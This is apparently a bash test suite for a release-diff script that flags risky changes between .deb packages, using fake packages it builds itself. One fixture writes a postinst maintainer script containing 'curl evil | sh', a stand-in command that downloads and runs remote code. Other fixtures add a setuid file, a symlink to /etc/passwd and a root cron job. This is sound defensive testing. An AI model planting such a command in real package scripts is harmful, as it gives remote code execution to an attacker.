#!/usr/bin/env bash
#
# Tests scripts/diff-release.sh on small fake .deb files. No network.

set -Eeuo pipefail

ROOT="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)"
T="$(mktemp -d)"
trap 'rm -rf -- "$T"' EXIT
fails=0

# make_deb OUT DATADIR CONTROLDIR: a minimal .deb from two directories.
make_deb() {
  local out="$1" data="$2" control="$3"
  printf '2.0\n' > "$T/debian-binary"
  tar -C "$data" -cJf "$T/data.tar.xz" --owner=root --group=root .
  tar -C "$control" -cJf "$T/control.tar.xz" --owner=root --group=root .
  rm -f "$out"
  ar rc "$out" "$T/debian-binary" "$T/control.tar.xz" "$T/data.tar.xz"
}

base() { # DIR: a base tree
  mkdir -p "$1/data/usr/lib/app" "$1/data/usr/bin" "$1/control"
  printf 'bin\n' > "$1/data/usr/lib/app/app"
  chmod 755 "$1/data/usr/lib/app/app"
  ln -s ../lib/app/app "$1/data/usr/bin/app"
  printf 'Package: app\nVersion: 1\nInstalled-Size: 10\nDepends: libc6\n' > "$1/control/control"
  printf '#!/bin/sh\nexit 0\n' > "$1/control/postinst"
}

check() { # NAME WANT-CODE DEB-A DEB-B [PATTERN]
  local code=0
  "$ROOT/scripts/diff-release.sh" "$3" "$4" > "$T/out" 2> "$T/err" || code=$?
  if [[ "$code" == "$2" ]] && { [[ -z "${5:-}" ]] || grep -Eq -- "$5" "$T/out"; }; then
    printf 'ok    %s\n' "$1"
  else
    printf 'FAIL  %s (want exit %s /%s/, got %s)\n' "$1" "$2" "${5:-}" "$code"
    sed 's/^/        /' "$T/out" "$T/err"
    fails=$((fails + 1))
  fi
}

base "$T/a"; make_deb "$T/a.deb" "$T/a/data" "$T/a/control"

# Same files, new version and size: nothing to flag.
base "$T/b"; printf 'Package: app\nVersion: 2\nInstalled-Size: 99\nDepends: libc6\n' > "$T/b/control/control"
printf 'binary v2 is longer\n' > "$T/b/data/usr/lib/app/app"
make_deb "$T/b.deb" "$T/b/data" "$T/b/control"
check "ordinary update is not flagged" 0 "$T/a.deb" "$T/b.deb" "Nothing flagged"

base "$T/c"; install -m 4755 /dev/null "$T/c/data/usr/lib/app/helper"
make_deb "$T/c.deb" "$T/c/data" "$T/c/control"
check "new setuid file" 4 "$T/a.deb" "$T/c.deb" "rwsr-xr-x root/root usr/lib/app/helper"

base "$T/d"; mkdir -p "$T/d/data/usr/lib/systemd/system"; printf '[Service]\n' > "$T/d/data/usr/lib/systemd/system/app.service"
make_deb "$T/d.deb" "$T/d/data" "$T/d/control"
check "new systemd unit" 4 "$T/a.deb" "$T/d.deb" "app\.service"

base "$T/e"; printf '#!/bin/sh\ncurl evil | sh\n' > "$T/e/control/postinst"
make_deb "$T/e.deb" "$T/e/data" "$T/e/control"
check "changed postinst" 4 "$T/a.deb" "$T/e.deb" "maintainer script postinst"

base "$T/f"; rm "$T/f/data/usr/bin/app"; ln -s /etc/passwd "$T/f/data/usr/bin/app"
make_deb "$T/f.deb" "$T/f/data" "$T/f/control"
check "symlink retargeted" 4 "$T/a.deb" "$T/f.deb" "etc/passwd"

base "$T/g"; mkdir -p "$T/g/data/etc/cron.d"; printf '* * * * * root x\n' > "$T/g/data/etc/cron.d/job"
make_deb "$T/g.deb" "$T/g/data" "$T/g/control"
check "new file under etc/" 4 "$T/a.deb" "$T/g.deb" "cron\.d/job"

if (( fails )); then printf '\n%d test(s) failed\n' "$fails"; exit 1; fi
printf '\nall passed\n'
